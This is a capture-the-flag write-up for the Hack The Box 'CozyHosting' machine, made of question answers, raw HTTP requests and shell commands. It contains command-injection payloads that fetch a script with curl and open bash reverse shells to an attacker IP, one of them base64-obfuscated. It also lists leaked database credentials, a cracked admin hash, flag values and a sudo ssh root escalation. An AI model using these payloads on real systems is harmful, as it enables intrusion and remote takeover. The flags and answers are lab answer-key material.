# Hack The Box - Easy - CozyHosting

## How many TCP ports are open on CozyHosting?

- Answer: 2

## The webserver on TCP port 80 issues a redirect to what domain?

- Answer: cozyhosting.htb

## What relative path on the webserver returns a 500 error?

- Answe: /error

## What is the Java web framework used in the web application?

- Answer: Spring Boot

## What endpoint is exposed in Spring Boot and is mainly used for debugging purposes?

- Answer: /actuator

## What is the username of the user's whose session is exposed?

- Answer: kanderson

## When a POST request is sent to /executessh, which of the two parameters is vulnerable to command injection?

- Answer: username

POST /executessh HTTP/1.1
Host: cozyhosting.htb
User-Agent: Mozilla/5.0 (X11; Linux x86*64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/\_;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 42
Origin: http://cozyhosting.htb
Connection: keep-alive
Referer: http://cozyhosting.htb/admin
Cookie: JSESSIONID=E9AC7ED4B782B2AAD0D5C4F5063CF499
Upgrade-Insecure-Requests: 1
Priority: u=0, i

host=10.10.16.144&username=username|whoami

## Command Injection

POST /executessh HTTP/1.1
Host: cozyhosting.htb
User-Agent: Mozilla/5.0 (X11; Linux x86*64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/\_;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 73
Origin: http://cozyhosting.htb
Connection: keep-alive
Referer: http://cozyhosting.htb/admin
Cookie: JSESSIONID=F590B511A071EDC144FED6311D2BCBA9
Upgrade-Insecure-Requests: 1
Priority: u=0, i

host=localhost&username=$(curl${IFS}10.10.16.144%3a8000/rv.sh);root

POST /executessh HTTP/1.1
Host: cozyhosting.htb
User-Agent: Mozilla/5.0 (X11; Linux x86*64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/\_;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 104
Origin: http://cozyhosting.htb
Connection: keep-alive
Referer: http://cozyhosting.htb/admin
Cookie: JSESSIONID=F590B511A071EDC144FED6311D2BCBA9
Upgrade-Insecure-Requests: 1
Priority: u=0, i

host=localhost&username=$(bash${IFS}-i${IFS}>%26${IFS}/dev/tcp/10.10.16.144/4444${IFS}0>%261);root

## Working Command Injection Reverse Shell

Took me time but I managed it

POST /executessh HTTP/1.1
Host: cozyhosting.htb
User-Agent: Mozilla/5.0 (X11; Linux x86*64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/\_;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 148
Origin: http://cozyhosting.htb
Connection: keep-alive
Referer: http://cozyhosting.htb/admin
Cookie: JSESSIONID=F590B511A071EDC144FED6311D2BCBA9
Upgrade-Insecure-Requests: 1
Priority: u=0, i

host=localhost&username=$(bash${IFS}-c${IFS}'echo${IFS}YmFzaCAtaSA%2bJiAvZGV2L3RjcC8xMC4xMC4xNi4xNDQvNDQ0NCAwPiYxCg%3d%3d|base64${IFS}-d|bash');root

## What user is the web application running as?

- Answer: /app/cloudhosting-0.0.1.jar

## What is the name of the file where application-related properties are stored in a Spring Boot application?

- Answer: application.properties

## What is the admin user's password for the web application?

unzip -p cloudhosting-0.0.1.jar BOOT-INF/classes/application.properties

- Credentials: postgres : Vg&nvzAQ7XxR

- Command: psql -h localhost -p 5432 -U postgres

- Password Hash ( ADMIN ): $2a$10$SpKYdHLB0FOaT7n3x72wtuS0yR8uqqbNNpIPjUb2MZib3H9kVO8dm

- Answer: manchesterunited

## User Flag

- Answer: 6f6ca63c81394639600074e2e222f934

## Root Flag

- Command: sudo ssh -o ProxyCommand='sh -c "bash </dev/tty >/dev/tty 2>&1"' localhost

- Answer: d9e2f5d8a0f039ee4cb9593fd2db809f
